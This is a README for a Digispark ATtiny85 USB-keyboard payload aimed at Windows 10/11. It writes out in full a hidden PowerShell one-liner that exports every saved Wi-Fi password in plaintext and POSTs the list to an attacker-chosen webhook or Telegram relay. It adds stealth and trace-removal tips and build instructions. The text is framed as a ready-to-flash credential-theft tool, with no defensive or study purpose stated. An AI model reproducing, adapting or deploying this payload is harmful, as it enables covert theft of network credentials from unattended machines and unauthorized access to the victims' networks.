# Wi-Fi Password Grabber — Digispark ATtiny85 payload

Payload that harvests every Wi-Fi profile saved on the machine, in plaintext, and POSTs the lot as
JSON to an endpoint you choose — a catch-all webhook, or a Telegram relay that lands it in a chat.

Build footprint: 4442 bytes of flash (54.2% of the usable 6012) and 201 bytes of RAM (39.3% of 512)
with `VIA_TELEGRAM 0`; 4462 bytes (54.5%) in the Telegram build, RAM unchanged. The 20-byte difference
is the longer URL in `PROGMEM`.

Target : Windows 10 / 11 (developed and tested against Windows 11 26H2, build 26300)

Needs : **no admin rights** — a logged-in, unlocked desktop session is enough

Hardware : Digispark ATtiny85 clone, flashed as a HID keyboard

Result : `[{"ssid":"...","password":"..."}]` delivered to your webhook, nothing written to the target

---

## What it does

The whole run takes about 5–10 seconds. The on-board LED (pin 1) is lit while the payload types and
goes out once the command has been handed over.

There is no UAC prompt and no elevation. `netsh wlan export profile key=clear` dumps the PSK of every
saved profile for the current user's adapters, and the run completed fine from a non-elevated shell on
26H2. That is deliberately the cheapest path: an administrative payload has to answer a UAC prompt,
which means `Alt+Y`, which means someone has to be sitting in front of the screen anyway. Skipping
admin removes a whole class of failure.

### 1. Open a console

`Win+R` → `cmd` → Enter. A plain, non-elevated `cmd` window is the perfect front end here — it is
already focused and it is not a window the typing has to guess at.

### 2. Type one PowerShell command

The console is used only as a launching pad. What gets typed is a single hidden PowerShell invocation:

```
powershell -nop -w h -c "…"
```

`-nop` skips the machine's profile script (`w` is the same argument properly abbreviated — both work),
`-w h` keeps the window invisible, `-c` runs the string. Execution policy does not gate `-Command`
strings, so this runs on a machine with a locked-down policy too — and, importantly, skips whatever
the machine's own profile does, which is the larger risk to a blind run.

The string inside is one line:

```powershell
$u='<your webhook>';
$d=$env:TEMP+'\w';
mkdir $d -Force|Out-Null;
netsh wlan export profile key=clear folder=$d|Out-Null;
irm $u -Method Post -ContentType 'application/json' -Body (
  gci $d\*.xml|%{
    $x=[xml](gc -Raw $_.FullName);
    [pscustomobject]@{ssid=$x.WLANProfile.name;password=$x.WLANProfile.MSM.Security.sharedKey.keyMaterial}
  }|ConvertTo-Json
);
rm $d -Recurse -Force -EA 0
```

Line by line: pick a scratch directory inside `%TEMP%`, export every profile into it, parse each
exported XML, project it down to two fields, serialise the array, POST it, delete the directory.

`-EA 0` on the cleanup is what makes the delete unconditional. If the POST throws, the `;`-chained
`rm` still runs and the run does not leave a pile of plaintext XML behind.

### 3. Done

`&exit` closes the console. `setup()` waits seven seconds, drops the LED, and the device sits idle
until unplugged.

---

## Choose the endpoint first

One switch decides where the capture goes. `grabber.ino` ships on `0`, whose URL is a placeholder that
does **not** resolve — set a real one either way before flashing.

### 0 — a catch-all webhook (default)

```c
#define VIA_TELEGRAM 0
#define WEBHOOK_URL "https://webhooktest.net/webhook/PASTE-YOUR-ID-HERE"
```

Any endpoint that takes a JSON POST works: webhook.site, webhooktest.net, a request bin, your own
listener. This is the shortest URL, so it is the smallest build, and the capture is readable straight
off the endpoint's own page. Nothing is needed on the host side beyond accepting the POST.

### 1 — a Telegram relay

```c
#define VIA_TELEGRAM 1
#define WEBHOOK_URL "https://<host>/<BOT_TOKEN>/<CHAT_ID>"
```

Deploy `telegram-webhook/` from this repo and set `TELEGRAM_BOT_TOKEN` and `TELEGRAM_CHAT_ID` on the
host, with both the bot token and the chat id also in the URL. The host forwards the POST to the chat,
so the passwords arrive as a message with no dashboard to check.

Two things about this build:

- **The chat id goes in the path, not a form field.** A JSON POST has no form body for it to arrive in,
  so a `chat_id` sent as `?chat_id=` or baked into the body is not where the payload can put it. The
  route is `/<token>/<chat_id>`; `/` and `/token` fall back to `TELEGRAM_CHAT_ID`.
- **`-Depth 3`** is added to `ConvertTo-Json` in this build so a nested `sharedKey` node cannot collapse
  into `System.Object[]` text on the way to the chat.

Get the chat id by messaging the bot once (`/start`) — a bot cannot open a conversation with a chat
that has never spoken to it, and a wrong id looks identical to a working one from the device's side.

If the host's config is wrong the capture is dropped in silence, which is the same as a closed lid for
a blind run, so hit `GET /` first: it reports `token=set` / `chat=set` without printing either value.

## Verify it worked

The POST body arrives as valid JSON. A single saved profile is serialised as a bare object instead of a
one-element array, so check for either shape:

```json
{
    "ssid":  "Test",
    "password":  "TestPassword"
}
```

Several profiles arrive as an array of those objects.

On the Telegram build one POST becomes one chat message, one profile per line (`password: … | ssid: …`).
A batch too long for a single message is split on profile boundaries across several, so a full profile
list is not truncated by the 4096-character cap.

`password: null` is expected for profiles without a PSK — open networks, and enterprise (`useOneX`)
profiles, which keep their credentials in a separate cache that `netsh wlan export` does not touch.
The `key=clear` flag covers PSKs only.

---

## Build and flash

Board is **Digispark (Default - 16.5MHz)** with the Digistump package installed.

The board's `upload.maximum_size` is 6012: the stock Digispark bootloader occupies the top 2 KB, so
that — not the chip's 8 KB — is the real ceiling.

**RAM is what actually gets tight, and it is the reason the script lives in `PROGMEM`.**

Declared the ordinary way, as a `const char[]`, the 405-character command is copied into RAM at boot
along with the USB stack. Measured, that build reports **`Data: 605 bytes (118.2%)`** against a 512-byte
part: it links, and then the stack runs into it. Flash is unaffected at that size, so the linker gives
no warning worth reading.

Instead the string is held in flash and streamed a byte at a time by `typeProgmem()` straight into
`DigiKeyboard.print()`, which brings the same build down to **201 bytes of RAM (39.3%)** and costs 68
bytes of flash. 201 bytes is the USB stack and report buffers, all statically allocated — there is no
heap here, so 39.3% is the floor rather than a peak.

Those figures are the ones to build against. Anything that adds string handling, a `String`, or a
second RAM-resident buffer will climb back toward the ceiling.

The staged command is 405 characters on the default endpoint, sent as raw HID keystrokes; the Telegram
build is longer by the URL difference.

Case in the source is deliberate: `powershell`, `-nop`, `Post`, `ConvertTo-Json` / `ConvertTo-json`,
`ssid` and
`password` are each written the way they have to arrive.

---

## Caveats

- **Requirements:** a booted, *unlocked* desktop. Nothing runs at the lock screen, and nothing runs
  before login.

- **Layout and Caps Lock.** `DigiKeyboard` resolves ASCII through a fixed US scancode table. On a
  non-US layout, symbols typed shift to different characters and the command falls apart. Caps Lock
  survives — PowerShell is case-insensitive for the cmdlets — but the webhook URL path may not be, so
  check the ID's case if captures arrive truncated. Check either before trusting a run.

- **Network dependency.** `netsh wlan export` is local and always succeeds; the POST is not. When the
  POST fails, `-EA 0` cleans up anyway and the capture is gone — there is no second chance and no
  retry. Confirm the device is online before it is inserted.

- **The seven-second wait is a budget, not a guarantee.** Runtime scales with profile count and with
  upstream latency. With many saved profiles on a slow link, the LED can go out while the POST is still
  in flight. The typed text is what completes; the delay only covers the script.

- **`%TEMP%\w` is a fixed name.** `mkdir -Force` reuses an existing `w` directory, and the trailing
  `rm -Recurse -Force` deletes it whether or not this run created it. A `w` folder already holding the
  user's files goes with it.

- **All profiles, not the connected one.** `netsh wlan export profile` exports every profile on every
  adapter, including other networks' PSKs and stale entries.

- **Plaintext.** The output is an unencrypted password list. Whatever the webhook is hosted on can
  read it, and `webhooktest.net` captures expire — fine for a demo, not for storage.

- **Focus races.** The delays assume a machine already logged in and responsive. On a freshly booted
  or heavily loaded machine, `Win+R`, the console and the typing can outrun the desktop. Give it longer,
  or wait until the machine is settled.

- **It leaves nothing behind** — no registry keys, no policy, no files — unless the temp folder
  survives a failed cleanup.
---